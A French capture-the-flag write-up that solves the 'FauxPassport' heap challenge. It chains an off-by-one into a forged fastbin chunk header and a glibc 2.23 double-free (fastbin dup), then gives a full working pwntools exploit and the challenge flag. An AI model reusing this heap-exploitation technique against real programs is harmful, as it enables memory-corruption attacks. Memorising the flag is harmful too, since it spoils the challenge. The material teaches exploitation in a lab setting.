# FauxPassport — pwn (dynamic)

- **ID :** 56
- **Catégorie :** pwn
- **Type :** dynamic
- **Service :** `nc pwn-fauxpassport.challenges.bsides.shellmates.club 11405`
- **Fichiers fournis :** `FauxPassport.zip` (`main.c`, binaire `chall`, `libc.so.6`, `ld-linux-x86-64.so.2`)

> Welcome to the Algerian borders!
> I was about to pass, but the security stopped me: "Not so **FAST**!"
> Can you get cleared?

Le service se présente comme un poste de douane. On peut signer son passeport (écrire un nom), l'afficher, déclarer un bagage (allouer un buffer et écrire dedans), déposer un bagage (`free`), ou tenter de traverser la frontière pour lire `flag.txt`. La source `main.c` est fournie, ainsi que la libc et le loader : on sait d'emblée qu'on va travailler sur le tas d'une **glibc 2.23** (Ubuntu 16.04). Le mot en majuscules **FAST** dans l'énoncé pointe évidemment vers les *fastbins*.

## La douane et son passeport en .bss

Le binaire n'est pas PIE et on a ses symboles dans la source. Les structures globales sont déclarées ainsi :

```c
#define MAX_BAGS 16
#define MAX_SIZE 0x70

char  *bags[MAX_BAGS];     // 0x602140
size_t sizes[MAX_BAGS];    // 0x6020a0

struct {
    char name[8];          // 0x602120
    unsigned long stamp;   // 0x602128
    char destination[8];   // 0x602130
    unsigned long cleared; // 0x602138
} __attribute__((aligned(16))) passport;
```

Les adresses viennent des symboles du binaire, et leur ordre est intéressant :

```text
00000000006020a0 B sizes
0000000000602120 B passport
0000000000602140 B bags
```

Le passeport est collé juste avant le tableau `bags`, et ses champs sont contigus :

| Offset | Adresse    | Champ         |
|--------|------------|---------------|
| +0x00  | `0x602120` | `name[8]`     |
| +0x08  | `0x602128` | `stamp`       |
| +0x10  | `0x602130` | `destination` |
| +0x18  | `0x602138` | `cleared`     |

Pour que la frontière s'ouvre, il faut que `passport.cleared` vaille `0x1337` :

```c
if (passport.cleared != 0x1337) {
    puts("[-] Not cleared. Back of the queue.");
    return;
}
```

## Un octet de trop dans sign_passport()

La fonction chargée de remplir le nom contient une boucle un peu trop généreuse :

```c
for (int i = 0; i <= 8; i++) {
    if (read(0, &passport.name[i], 1) != 1) break;
    if (passport.name[i] == '\n') {
        passport.name[i] = 0;
        break;
    }
}
```

La condition va jusqu'à `i = 8` inclus alors que `name` ne fait que 8 octets (indices `0..7`). Le neuvième octet lu atterrit donc dans `passport.stamp`, le champ suivant. Comme `stamp` vaut zéro au départ, on peut fixer son octet de poids faible à la valeur de notre choix, à condition de ne pas envoyer de saut de ligne avant. Un seul octet suffit pour le transformer en `0x71`, et on verra pourquoi ce `0x71` est exactement ce qu'il faut.

## Un fastbin qui oublie de remettre le pointeur à NULL

La seconde faiblesse est dans `drop_bag()` :

```c
void drop_bag() {
    unsigned long idx = get_idx();
    free(bags[idx]);
    puts("[+] Bag dropped.");
}
```

Après le `free`, `bags[idx]` n'est pas remis à `NULL`. On peut donc libérer deux fois le même pointeur, ou réutiliser un pointeur déjà libéré. Et la libc fournie est ancienne, ce qui rend la chose très permissive : pas de tcache (apparu en 2.26), pas de safe-linking (apparu en 2.32), et la protection contre le double free d'une fastbin ne vérifie que le sommet courant de la liste (`if (old == p) error`). La séquence classique **A, B, A** passe donc sans broncher, puisque entre les deux libérations de A le sommet est B.

## Fabriquer un faux chunk dans le passeport

L'objectif est d'obtenir un `malloc()` qui renvoie un pointeur à l'intérieur du passeport, puis d'écrire dedans via `declare_bag()` pour placer `0x1337` dans `cleared`. Le mécanisme d'allocation est le suivant :

```c
unsigned long size = read_num();
if (size == 0 || size > MAX_SIZE) return;   // MAX_SIZE = 0x70
bags[idx] = malloc(size);
sizes[idx] = size;
read(0, bags[idx], size);
```

On choisit une demande de `0x60` octets : glibc ajoute l'en-tête de `0x10` et aligne, ce qui donne un chunk de taille **0x70** (fastbin index 5). Le champ `size` d'un chunk de cette taille doit valoir `0x71` (taille `0x70` plus le bit `PREV_INUSE`). Or, si on regarde la mémoire à l'adresse `0x602120` (le début de `passport`), on trouve :

- `0x602120` : `prev_size`, qui recouvre les 8 octets de `name` (peu importe leur valeur) ;
- `0x602128` : `size`, qui recouvre `stamp`, que l'on peut justement régler à **0x71** grâce à l'off-by-one de `sign_passport()`.

On a donc un **faux en-tête de chunk valide** à `0x602120`. Si la fastbin pointe sur cette adresse, le prochain `malloc(0x60)` vérifie que `chunksize(fake) == 0x70` (c'est bon, `stamp == 0x71`) et retourne `fake + 0x10 = 0x602130`, soit `passport.destination`. Écrire dans ce buffer revient à écrire les 8 premiers octets dans `destination`, puis les 8 suivants dans `cleared` : il n'y a plus qu'à y mettre `0x1337`.

## A, B, A pour empoisonner la fastbin

Avec deux chunks A (bag 0) et B (bag 1) de taille 0x70, le double free se déroule ainsi :

```text
free(A) : fastbin = A
free(B) : fastbin = B -> A
free(A) : fastbin = A -> B -> A   (la vérification ne regarde que le sommet B != A)
```

Ensuite, on enchaîne les allocations de `0x60` :

1. `malloc(0x60)` retourne **A**. La tête de liste devient **B**. On écrit dans A son champ `fd` = `0x602120` (le faux chunk).
2. `malloc(0x60)` retourne **B**. La tête de liste devient A.
3. `malloc(0x60)` retourne **A**. La tête de liste devient A->fd = `0x602120`.
4. `malloc(0x60)` retourne le faux chunk `0x602130`. On écrit `destination` puis `cleared = 0x1337`.

Il ne reste alors qu'à choisir l'option 5 pour traverser la frontière.

## Le script d'exploitation complet

Le script `challenges/pwn/fauxpassport/solve.py` enchaîne toutes ces étapes, que ce soit en local ou contre le service distant :

```python
#!/usr/bin/env python3
"""
Exploit FauxPassport (pwn, BSides Algiers 2k26) — glibc 2.23 fastbin dup.

Usage:
  python3 solve.py local
  python3 solve.py pwn-fauxpassport.challenges.bsides.shellmates.club:11405
"""
from pwn import *
import sys, os

context.arch = 'amd64'
context.log_level = 'info'


def start(target):
    if target == 'local':
        here = os.path.dirname(os.path.abspath(__file__))
        # Le dossier extrait de l'archive s'appelle FauxPassport/
        for d in (os.path.join(here, 'FauxPassport'), here):
            if os.path.exists(os.path.join(d, 'chall')):
                return process(['./chall'], cwd=d)
        raise SystemExit('binaire chall introuvable en local')
    host, port = target.rsplit(':', 1)
    return remote(host, int(port))


def declare(p, idx, size, data):
    p.sendlineafter(b'> ', b'3')
    p.sendlineafter(b'Index: ', str(idx).encode())
    p.sendlineafter(b'Size: ', str(size).encode())
    p.sendafter(b'Contents: ', data)
    p.recvuntil(b'declared.\n')


def drop(p, idx):
    p.sendlineafter(b'> ', b'4')
    p.sendlineafter(b'Index: ', str(idx).encode())
    p.recvuntil(b'Bag dropped.\n')


def main():
    target = sys.argv[1] if len(sys.argv) > 1 else 'local'
    p = start(target)

    # 1) Deux chunks de taille 0x70 (demande 0x60) pour le fastbin.
    declare(p, 0, 0x60, b'A' * 0x60)
    declare(p, 1, 0x60, b'B' * 0x60)

    # 2) Double free A, B, A : la glibc 2.23 ne vérifie que le sommet de la
    #    fastbin (pas de tcache, pas de safe-linking).
    drop(p, 0)
    drop(p, 1)
    drop(p, 0)

    # 3) Débordement d'un octet de sign_passport() : name[8] écrase le premier
    #    octet de stamp. On met 0x71 pour fabriquer un faux en-tête de chunk
    #    à l'adresse 0x602120 (size = 0x71).
    p.sendlineafter(b'> ', b'1')
    p.sendafter(b'Name: ', b'A' * 8 + b'\x71')
    p.recvuntil(b'Signed.\n')

    # 4) Fastbin dup vers 0x602120 (passport - 0x10).
    #    -> malloc #1 renvoie A, on empoisonne A->fd = 0x602120.
    declare(p, 0, 0x60, p64(0x602120) + b'\x00' * (0x60 - 8))
    #    -> malloc #2 renvoie B.
    declare(p, 1, 0x60, b'C' * 0x60)
    #    -> malloc #3 renvoie A, la fastbin pointe maintenant sur 0x602120.
    declare(p, 2, 0x60, b'D' * 0x60)
    #    -> malloc #4 renvoie 0x602130 (passport.destination).
    #       On écrit 8 octets de destination puis cleared = 0x1337.
    payload = b'DZ\x00\x00\x00\x00\x00\x00' + p64(0x1337) + b'\x00' * (0x60 - 16)
    declare(p, 3, 0x60, payload)

    # 5) Traversée de la frontière.
    p.sendlineafter(b'> ', b'5')
    p.recvuntil(b'Welcome to Algeria! ')
    flag = p.recvline().strip()
    print(flag.decode(errors='replace'))
    p.close()


if __name__ == '__main__':
    main()
```

Quelques choix de valeurs méritent d'être explicités, car ce sont eux qui font échouer ou réussir l'exploit. `stamp` doit valoir `0x71` et non `0x70` : le bit de poids faible `PREV_INUSE` doit être à 1 dans le champ `size` d'un chunk alloué. La taille demandée doit être `0x60` et pas `0x70` : une demande de `0x70` donnerait un chunk de `0x80`, et la vérification de taille de la fastbin échouerait face à un faux chunk de `0x70`. Il ne faut pas mettre de newline dans les 9 octets du nom, sinon `sign_passport()` s'arrête avant d'écrire dans `stamp`. Enfin, après le quatrième `malloc`, l'écriture de `0x60` octets déborde sur le tableau `bags`, situé juste après `passport` : ça n'est pas grave car on enchaîne immédiatement sur l'option 5 sans réutiliser les bagages. Avec une glibc moderne (tcache + safe-linking), cette technique ne fonctionnerait pas telle quelle ; ici la libc fournie est bien la `GNU C Library (Ubuntu GLIBC 2.23-0ubuntu11.3)`.

Testé en local avec un `flag.txt` factice puis sur le service distant, le script affiche :

```text
$ python3 solve.py pwn-fauxpassport.challenges.bsides.shellmates.club:11405
[+] Opening connection to pwn-fauxpassport... on port 11405: Done
shellmates{0ff_by_0n3_s1gn4tur3_f0rg3d_th3_st4mp}
```

## Le flag

```text
shellmates{0ff_by_0n3_s1gn4tur3_f0rg3d_th3_st4mp}
```
